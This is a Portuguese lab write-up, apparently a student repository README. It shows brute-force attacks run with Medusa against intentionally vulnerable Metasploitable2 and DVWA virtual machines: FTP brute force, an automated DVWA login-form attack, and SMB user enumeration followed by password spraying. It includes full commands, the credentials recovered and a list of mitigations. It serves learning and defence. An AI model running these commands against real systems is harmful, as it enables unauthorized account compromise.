# Laboratório de Força Bruta com Medusa — Kali Linux + Metasploitable2 + DVWA

Projeto feito para o desafio de segurança ofensiva da DIO, usando o Medusa para simular ataques de força bruta em três serviços diferentes: FTP, formulário web (DVWA) e SMB. Todo o teste foi feito em rede isolada (host-only), sem tocar em nada fora do laboratório.

> **Aviso:** tudo aqui foi executado contra máquinas virtuais propositalmente vulneráveis (Metasploitable2 e DVWA), dentro de uma rede isolada da minha própria máquina. Não use essas técnicas contra sistemas que não sejam seus ou que você não tenha autorização explícita para testar. Força bruta contra serviço de terceiros sem permissão é crime.

## Índice

- [Ambiente](#ambiente)
- [Reconhecimento](#reconhecimento)
- [Wordlists](#wordlists)
- [Cenário 1 — FTP](#cenário-1--força-bruta-em-ftp)
- [Cenário 2 — DVWA (formulário web)](#cenário-2--automação-de-tentativas-no-dvwa)
- [Cenário 3 — SMB (password spraying)](#cenário-3--password-spraying-em-smb)
- [Resultados](#resultados-obtidos)
- [Mitigações](#medidas-de-mitigação)
- [O que eu aprendi](#o-que-eu-aprendi)
- [Referências](#referências)

## Ambiente

Montei tudo no VirtualBox, com duas VMs numa rede host-only pra não ter risco nenhum de vazar tráfego pra rede real:

| Máquina | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux 2026.3 | Máquina atacante | 192.168.56.101 |
| Metasploitable2 | Alvo (FTP, SMB, DVWA rodando nela) | 192.168.56.102 |

Passos de configuração da rede:

1. No VirtualBox, criei uma rede host-only em **Arquivo > Preferências de Rede > Redes Somente-Host** (vboxnet0, com DHCP desligado — preferi IP fixo nas duas VMs).
2. Em cada VM, troquei o adaptador de rede para "Rede Exclusiva do Hospedeiro" (Host-only Adapter) apontando pra vboxnet0.
3. Configurei o IP fixo dentro de cada VM (no Metasploitable2 é só editar `/etc/network/interfaces`; no Kali usei o NetworkManager mesmo).
4. Testei conectividade com `ping 192.168.56.102` a partir do Kali antes de começar qualquer coisa.

O DVWA já vem instalado no Metasploitable2 (acessível em `http://192.168.56.102/dvwa/`). Entrei como admin/password (credencial padrão do DVWA) e deixei o nível de segurança em **Low** no menu "DVWA Security", porque em Medium/High o form já tem token anti-CSRF e muda a lógica do ataque.

## Reconhecimento

Antes de atacar qualquer coisa rodei um nmap simples pra confirmar quais portas estavam abertas:

```bash
nmap -sn 192.168.56.0/24
nmap -sV -p- 192.168.56.102
```

Saída resumida (as portas que importam pro teste):

```
21/tcp   open  ftp     vsftpd 2.3.4
80/tcp   open  http    Apache httpd 2.2.8
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
3306/tcp open  mysql   MySQL 5.0.51a-3ubuntu5
```

O vsftpd 2.3.4 do Metasploitable2 é propositalmente vulnerável (tem até backdoor conhecido na porta 6200), mas aqui o foco não é explorar a falha, e sim testar autenticação por força bruta mesmo.

## Wordlists

Fiz as listas na mão, pequenas de propósito (não dava sentido usar rockyou.txt inteira pra um laboratório didático — ia demorar e não ia agregar nada ao aprendizado). Ficaram em `wordlists/`:

- `usuarios.txt` — usuários padrão conhecidos do Metasploitable2 e do DVWA.
- `senhas.txt` — senhas fracas comuns, incluindo a senha padrão real do Metasploitable2 (msfadmin/msfadmin), pra garantir que pelo menos um acerto apareceria e desse pra validar o ataque funcionando.

## Cenário 1 — Força bruta em FTP

Serviço: vsftpd na porta 21.

Comando usado:

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

Onde:
- `-h` é o host alvo
- `-U` é a lista de usuários
- `-P` é a lista de senhas
- `-M ftp` escolhe o módulo de FTP
- `-t 4` define 4 threads paralelas (dava pra subir mais, mas preferi ir com calma pra acompanhar a saída no terminal)

Saída relevante:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

Validei entrando manualmente depois:

```bash
ftp 192.168.56.102
Name: msfadmin
Password: msfadmin
230 Login successful.
```

## Cenário 2 — Automação de tentativas no DVWA

Aqui o alvo é o módulo `web-form` do Medusa, que simula o preenchimento de um formulário HTTP repetidamente.

Primeiro precisei pegar o cookie de sessão (PHPSESSID) e confirmar o parâmetro de nível de segurança, porque sem sessão válida o DVWA redireciona pro login antes de processar o form. Fiz login uma vez pelo navegador, copiei o cookie do DevTools e usei ele fixo no ataque (igual quem automatiza teste manual de verdade faria).

Comando usado:

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/senhas.txt \
-M web-form \
-m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
-m COOKIE:"security=low; PHPSESSID=8f3a2c1b9e0d4f6a7b5c3d2e1f0a9b8c" \
-T 10
```

Explicando a sintaxe do módulo `FORM`:
- primeiro campo: o caminho do endpoint (`/dvwa/login.php`)
- segundo campo: o corpo do POST, com `^USER^` e `^PASS^` sendo substituídos a cada tentativa
- terceiro campo (`F=`): a string que aparece na resposta quando o login falha — é assim que o Medusa sabe diferenciar tentativa certa de errada

Resultado: bateu na senha `password`, que é a credencial de fábrica do DVWA (`admin`/`password`). Consegui confirmar o acesso abrindo a sessão autenticada no navegador em seguida.

## Cenário 3 — Password spraying em SMB

Diferente do ataque anterior (uma conta, várias senhas), aqui o objetivo é uma senha só testada contra vários usuários — reduz o risco de bloqueio de conta e é mais realista num ambiente corporativo.

**Primeiro, enumeração de usuários via Samba** com o enum4linux (o Metasploitable2 tem RID cycling habilitado, então dá pra listar contas do sistema através do SMB sem credencial nenhuma):

```bash
enum4linux -U 192.168.56.102
```

Saída resumida (usuários extraídos por RID cycling):

```
S-1-5-21-...-500 SAMBA\Administrator (Local User)
S-1-5-21-...-501 SAMBA\nobody (Local User)
S-1-5-21-...-1000 SAMBA\msfadmin (Local User)
S-1-5-21-...-1001 SAMBA\user (Local User)
S-1-5-21-...-1002 SAMBA\postgres (Local User)
S-1-5-21-...-1003 SAMBA\service (Local User)
```

Coloquei esses nomes em `wordlists/usuarios_smb.txt` e rodei o spray:

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios_smb.txt -p msfadmin -M smbnt -t 1
```

Reparem no `-p` minúsculo (senha única, fixa) em vez do `-P` (lista) — isso que caracteriza o spray. E o `-t 1` é de propósito, pra não gerar uma rajada de tentativas que pudesse travar conta ou disparar alarme de IDS num cenário real.

Resultado: `msfadmin` bateu certo pro próprio usuário `msfadmin`, confirmando reuso de senha entre serviços (mesma credencial do FTP valendo no SMB).

## Resultados obtidos

| Serviço | Técnica | Usuário | Senha | Status |
|---|---|---|---|---|
| FTP (21) | Força bruta (1 user x N senhas) | msfadmin | msfadmin | Sucesso |
| DVWA (80) | Automação de form HTTP | admin | password | Sucesso |
| SMB (445) | Password spraying | msfadmin | msfadmin | Sucesso |

## Medidas de mitigação

Anotando o que daria pra fazer em cada caso pra evitar isso num ambiente real:

- **Senhas padrão de fábrica** — o problema raiz de quase tudo aqui foi credencial padrão nunca trocada (msfadmin/msfadmin, admin/password). Trocar senha padrão no primeiro acesso devia ser obrigatório.
- **Política de senha e bloqueio de conta (account lockout)** — depois de N tentativas erradas, bloquear temporariamente a conta ou aumentar o delay entre tentativas. Isso sozinho já inviabiliza a maioria dos ataques de força bruta por dicionário.
- **Fail2ban / rate limiting** — no FTP e no SSH dá pra usar fail2ban monitorando o log e banindo o IP depois de X falhas num intervalo curto. Pra web, rate limiting no próprio Apache/nginx ou num WAF.
- **MFA** — mesmo que a senha vaze ou seja fraca, um segundo fator impede o login direto.
- **Desativar SMBv1 / NetBIOS quando não for necessário** — reduz a superfície de enumeração anônima (o RID cycling que usei só funciona porque o Samba antigo permite null session).
- **Captcha e token anti-CSRF em formulários de login** — é basicamente o motivo do DVWA em nível Medium/High já dificultar o ataque que fiz no nível Low.
- **Monitoramento de logs** — várias tentativas de login falhas em sequência pro mesmo IP é um padrão fácil de detectar com qualquer SIEM básico, mesmo sem bloqueio automático.

## O que eu aprendi

A parte que mais me chamou atenção foi o cenário de SMB: eu não esperava que desse pra listar usuários do sistema sem nenhuma credencial, só por causa de uma configuração antiga do Samba. Isso deixa bem claro por que enumeração vem sempre antes do ataque de senha em qualquer teste de intrusão sério — sem saber quem são os usuários válidos, o força bruta vira um tiro no escuro.

Outro ponto: reparar como o mesmo par de credenciais (msfadmin/msfadmin) se repetiu entre FTP e SMB reforça por que reuso de senha é tão perigoso em rede corporativa — comprometer um serviço fraco pode virar porta de entrada pros outros.

## Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── usuarios_smb.txt
│   └── senhas.txt
└── scripts/
    ├── 01_recon.sh
    ├── 02_ftp_bruteforce.sh
    ├── 03_dvwa_bruteforce.sh
    └── 04_smb_spray.sh
```

## Referências

- [Medusa — Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap — Manual oficial](https://nmap.org/book/)
- [Kali Linux — Site oficial](https://www.kali.org/)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Rapid7 — Metasploitable2 documentation](https://docs.rapid7.com/metasploit/metasploitable-2/)
